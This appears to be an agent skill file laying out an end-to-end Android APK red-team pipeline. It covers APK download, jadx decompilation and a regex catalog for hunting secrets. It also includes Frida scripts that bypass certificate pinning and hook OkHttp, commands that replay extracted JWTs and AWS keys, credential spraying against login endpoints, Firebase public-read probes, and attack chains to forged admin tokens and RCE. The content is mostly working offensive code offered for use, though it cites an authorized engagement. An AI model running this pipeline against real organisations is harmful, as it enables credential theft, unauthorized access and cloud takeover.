---
name: apk-redteam-pipeline
description: End-to-end Android APK red-team pipeline — automated APK acquisition (Play Store + apkpure + apkmirror fallback), jadx decompilation, secret/URL/JWT/Firebase grep, pinned-cert extraction, exported-component enumeration, Frida runtime instrumentation templates, intent-injection probes. Built from an authorized external red-team engagement where 7 APKs were pulled manually, 4 download attempts truncated, and a hardcoded JWT + 30 internal API endpoints were recovered from one of the apps. Use when target has a mobile app catalogue (Play Store developer page), when you find an APK URL hosted on a web server, or when post-recon mentions "mobile app" in scope.
sources: authorized-engagement
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Play Store developer page for target org"
  - "*.apk files hosted on target subdomains"
  - "package IDs in stealer logs (com.<brand>.app pattern)"
  - "bug bounty scope lists 'Android' or 'mobile'"
  - "customer-facing app, dealer/partner portal, or employee companion app"
skip_if:
  - "iOS-only target (use ios-redteam-pipeline instead)"
  - "React Native / Flutter web apps already covered by JS bundle analysis"
  - "server-side only assessment with no mobile surface"
related_skills:
  hunt-cloud-misconfig: "Firebase public-read post-discovery"
  hunt-api-misconfig: "JWT manipulation + mass-assignment on discovered endpoints"
  offensive-osint: "Play Store / APKMirror enum is broader OSINT"
  evidence-hygiene: "extracted secrets need redaction before report inclusion"
  cloud-iam-deep: "APK-extracted AWS/GCP/Azure creds → IAM escalation"
  hunt-rce: "hardcoded HS256 secret → forge admin token → RCE sink"

## GRAPH

### 1. INVENTORY_APPS
type: act
action: "Enumerate all org-owned apps from Play Store developer page"
run: |
  curl -sk -A "Mozilla/5.0" "https://play.google.com/store/apps/developer?id=$BRAND_NAME" -o /tmp/dev.html
  grep -oE 'id=[a-zA-Z0-9._]+' /tmp/dev.html | sort -u
  # Also try brand permutations: com.<brand>.app, com.<brand>.mobile, in.<brand>.dealer
  # Cross-reference stealer logs if available: grep 'com\.<brand>\.' creds_userpass.txt
→ 2. ACQUIRE_APKS

### 2. ACQUIRE_APKS
type: act
action: "Download each APK via apkpure (primary), apkmirror (secondary), apkpure web (tertiary)"
run: |
  # Primary: APKPure direct
  curl -sk -L --max-time 60 "https://d.apkpure.net/b/APK/$PACKAGE_ID?version=latest" -o "$PACKAGE_ID.apk"
  # Secondary: APKMirror search
  curl -sk -A "Mozilla/5.0" "https://www.apkmirror.com/?post_type=app_release&searchtype=apk&s=$BRAND" \
    | grep -oE 'href="[^"]+\.apk[^"]*"' | sort -u
  # Tertiary: APKPure web
  curl -sk "https://apkpure.com/search?q=$BRAND" | grep -oE 'data-dt-app="[^"]+"'
note: "XAPK = zip of split APKs. Use 7z x for truncated CDN downloads. Don't skip older versions on APKMirror — removed secrets may still be active server-side"
→ 3. DECOMPILE

### 3. DECOMPILE
type: act
action: "Decompile APKs with jadx and extract raw strings from DEX"
run: |
  # Handle XAPK first
  file "$PACKAGE_ID.apk" | grep -q Zip && {
    7z x -y "$PACKAGE_ID.apk" -o"extracted_$PACKAGE_ID"
    for inner in extracted_$PACKAGE_ID/*.apk; do
      jadx -d "decompiled_${PACKAGE_ID}_$(basename "$inner" .apk)/" "$inner"
    done
  } || {
    jadx -d "decompiled_$PACKAGE_ID/" "$PACKAGE_ID.apk"
  }
  # Fast strings pass
  find "extracted_$PACKAGE_ID" -name "classes*.dex" -exec strings -8 {} \; > "strings_$PACKAGE_ID.txt"
→ 4. SECRET_GREP

### 4. SECRET_GREP
type: extract
action: "Run 60-pattern secret catalog against strings + decompiled source"
run: |
  S="strings_$PACKAGE_ID.txt"
  # Owned-domain URLs
  grep -oE 'https?://[a-zA-Z0-9.-]+\.$TARGET_DOMAIN[a-zA-Z0-9./_?=&%-]*' "$S" | sort -u
  # Internal IPs
  grep -oE 'https?://(10\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.|127\.)[0-9.]+(:[0-9]+)?[a-zA-Z0-9./_?=&-]*' "$S"
  # AWS keys
  grep -oE 'AKIA[A-Z0-9]{16}' "$S"
  grep -oE 'aws_secret_access_key[\s:=]+[A-Za-z0-9/+=]{40}' "$S"
  # Google API keys
  grep -oE 'AIza[A-Za-z0-9_-]{35}' "$S"
  # JWTs
  grep -oE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*' "$S"
  # GitHub/GitLab PATs
  grep -oE 'gh[ps]_[A-Za-z0-9]{36}' "$S"; grep -oE 'glpat-[A-Za-z0-9_-]{20}' "$S"
  # Slack, OpenAI, Anthropic, Twilio, Stripe, Mailgun, SendGrid
  grep -oE 'xox[pbar]-[A-Za-z0-9-]+' "$S"; grep -oE 'sk-[A-Za-z0-9]{48}' "$S"
  grep -oE 'sk-ant-[A-Za-z0-9_-]{90,}' "$S"; grep -oE 'AC[a-f0-9]{32}' "$S"
  grep -oE 'sk_live_[A-Za-z0-9]{24}' "$S"; grep -oE 'SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}' "$S"
  # OAuth client secrets
  grep -oE 'client_secret["\s:=]+[A-Za-z0-9_-]{24,}' "$S"
  # Hardcoded passwords (high FP — manual review)
  grep -oE '"password"\s*:\s*"[^"]+"|password\s*=\s*"[^"]+"' decompiled_$PACKAGE_ID/sources/**/*.java 2>/dev/null
pass: "any secret or internal URL found" → 5. TRIAGE_SECRETS
fail: "no secrets found" → 6. EXTRACT_CERTS

### 5. TRIAGE_SECRETS
type: decide
action: "Classify each finding and route to next action"
conditions:
  - "Active JWT (not expired)" → 9. VALIDATE_SECRET
  - "Expired JWT" → 6. EXTRACT_CERTS
  - "AWS access key (AKIA)" → 9. VALIDATE_SECRET
  - "Firebase project_id + web_api_key" → 10. TEST_FIREBASE
  - "Google API key (AIza)" → 9. VALIDATE_SECRET
  - "Hardcoded creds" → 9. VALIDATE_SECRET
  - "Internal URLs only (no live secrets)" → 6. EXTRACT_CERTS
note: "Expired JWTs still yield endpoint structure, signing algorithm, path tokens. Don't discard"

### 6. EXTRACT_CERTS
type: extract
action: "Find pinned certificates and extract subject/SAN for new host discovery"
run: |
  find "extracted_$PACKAGE_ID/assets" -iname "*.cer" -o -iname "*.der" -o -iname "*.pem" -o -iname "*.crt" 2>/dev/null
  find "extracted_$PACKAGE_ID" -name "network_security_config.xml" -exec cat {} \;
  for cert in $(find "extracted_$PACKAGE_ID/assets" -iname "*.cer" 2>/dev/null); do
    openssl x509 -in "$cert" -noout -text 2>/dev/null | grep -E 'Subject:|DNS:|Issuer:'
  done
pass: "new internal API host discovered via cert SAN" → 7. ENUM_COMPONENTS
fail: "no certs or no new hosts" → 7. ENUM_COMPONENTS
note: "Cert SAN names can reveal hosts not found in passive recon"

### 7. ENUM_COMPONENTS
type: extract
action: "Find exported components (activities/services/receivers/providers) in AndroidManifest"
run: |
  cat "decompiled_$PACKAGE_ID/resources/AndroidManifest.xml" | grep -E 'android:exported="true"'
  # For each exported component check:
  # - Does it accept extras that flow into a WebView? (intent → WebView → XSS / file://)
  # - Does it accept URI extras? (potential SSRF via deep link)
  # - Does it pass extras to other Activities? (intent redirection)
pass: "exported components with WebView/URI extras found" → 8. RUNTIME_INSTRUMENT
fail: "no exploitable exported components" → 8. RUNTIME_INSTRUMENT

### 8. RUNTIME_INSTRUMENT
type: probe
action: "Use Frida to bypass cert pinning, hook HTTP requests, dump runtime tokens"
run: |
  # Cert pinning bypass
  frida -U -l frida-script-pinning-bypass.js -f $PACKAGE_ID --no-pause
  # Hook OkHttp requests (see PAYLOADS section)
  frida -U -l frida-hook-http.js -f $PACKAGE_ID --no-pause
  # Or use objection for quick exploration
  objection --gadget $PACKAGE_ID explore
  # Then capture traffic through mitmproxy
  mitmproxy --listen-port 8080
pass: "new API endpoints or tokens captured at runtime" → 5. TRIAGE_SECRETS
fail: "no additional runtime findings" → 11. WRITE_FINDINGS
note: "Never run Frida on a production device — use rooted emulator only"

### 9. VALIDATE_SECRET
type: probe
action: "Test if extracted secret is still live and what access it grants"
run: |
  # AWS key
  AWS_ACCESS_KEY_ID=$KEY AWS_SECRET_ACCESS_KEY=$SECRET aws sts get-caller-identity
  # Google API key
  curl -s "https://www.googleapis.com/customsearch/v1?key=$APIKEY&q=test"
  # JWT — replay against discovered API host
  curl -s -H "Authorization: Bearer $JWT" "https://api.$TARGET/v1/users/me"
  # Hardcoded creds — spray against login endpoints
  curl -s -X POST "https://$TARGET/api/auth/login" \
    -H "Content-Type: application/json" -d '{"username":"$USER","password":"$PASS"}'
pass: "credential grants access" → 11. WRITE_FINDINGS
fail: "credential expired/revoked" → 6. EXTRACT_CERTS

### 10. TEST_FIREBASE
type: probe
action: "Test Firebase for public read access on Firestore, RTDB, and Storage"
run: |
  # Firestore public read
  curl -s "https://firestore.googleapis.com/v1/projects/$PROJECT_ID/databases/(default)/documents/users"
  # Realtime DB public read
  curl -s "https://$PROJECT_ID.firebaseio.com/.json"
  # Storage bucket listing
  curl -s "https://firebasestorage.googleapis.com/v0/b/$BUCKET/o"
pass: "public data readable" → 11. WRITE_FINDINGS
fail: "all locked down" → 7. ENUM_COMPONENTS

### 11. WRITE_FINDINGS
type: report
severity: "High (live secret) | Medium (internal API surface) | Low (expired credential intel)"
title: "APK Secret/Endpoint Leakage — {finding_type} in {package_id}"
evidence:
  - "extracted secret value (redacted for report)"
  - "decoded JWT payload showing claims"
  - "API endpoint inventory from strings"
  - "validation result showing secret is live"
  - "APK version + download source for reproduction"
capture: |
  scripts/capture.sh <id> apk-reverse <package_id>

## PAYLOADS

### pinning-bypass
context: "Universal cert pinning bypass for OkHttp + HttpsURLConnection"
values: |
  Java.perform(function() {
    try {
      var CertificatePinner = Java.use('okhttp3.CertificatePinner');
      CertificatePinner.check.overload('java.lang.String', 'java.util.List').implementation = function() {
        console.log('[+] OkHttp pinning bypassed for: ' + arguments[0]); return;
      };
    } catch (e) {}
    try {
      var TrustManagerImpl = Java.use('com.android.org.conscrypt.TrustManagerImpl');
      TrustManagerImpl.verifyChain.implementation = function(chain) {
        console.log('[+] TrustManagerImpl verifyChain bypassed'); return chain;
      };
    } catch (e) {}
  });

### frida_hook_http
context: "Hook OkHttp to log all request URLs and headers"
values: |
  Java.perform(function() {
    var OkHttpClient = Java.use('okhttp3.OkHttpClient');
    OkHttpClient.newCall.implementation = function(req) {
      console.log('[REQ] ' + req.url().toString());
      console.log('[HDRS] ' + req.headers().toString());
      return this.newCall(req);
    };
  });

### secret_grep_patterns
context: "60-pattern secret catalog for APK strings"
values: |
  AKIA[A-Z0-9]{16}                              # AWS Access Key
  aws_secret_access_key[\s:=]+[A-Za-z0-9/+=]{40} # AWS Secret
  AIza[A-Za-z0-9_-]{35}                          # Google API key
  ya29\.[A-Za-z0-9_-]+                           # Google OAuth refresh
  gh[ps]_[A-Za-z0-9]{36}                         # GitHub PAT
  glpat-[A-Za-z0-9_-]{20}                        # GitLab PAT
  xox[pbar]-[A-Za-z0-9-]+                        # Slack token
  sk-[A-Za-z0-9]{48}                             # OpenAI API key
  sk-ant-[A-Za-z0-9_-]{90,}                      # Anthropic API key
  AC[a-f0-9]{32}                                 # Twilio Account SID
  sk_live_[A-Za-z0-9]{24}                        # Stripe live key
  SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}      # SendGrid
  eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]* # JWT

## VALIDATION

Before reporting, answer:
1. **Is the secret live?** Must validate: AWS sts get-caller-identity, JWT replay, Firebase read, cred login — expired/revoked secrets are intel, not findings
2. **What data is at risk?** Name specific: user PII, payment data, internal API access, cloud resource control
3. **Can it be reproduced?** Provide: APK version + download URL, exact grep command, validation curl

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| AWS key extracted from APK | cloud-iam-deep | IAM enumeration → privilege escalation → cloud-plane takeover |
| API endpoint inventory | hunt-api-misconfig | mass-assignment / broken auth on discovered endpoints |
| HS256 secret from APK | hunt-rce | forge admin JWT → admin API → eval/template sink → RCE |
| Internal hostname from cert SAN | offensive-osint | CT lookup → sibling subdomain discovery → expanded surface |
| Firebase project_id | hunt-cloud-misconfig | public Firestore/RTDB/Storage read |

## REFERENCES

- Authorized engagement: 7 APKs from conglomerate, hardcoded JWT (expired 8yr) + 30 /v1/* endpoints in one APK — path tokens + API surface map useful post-VPN
- Truncated XAPK downloads from APKPure CDN — use 7z x instead of unzip for lenient extraction
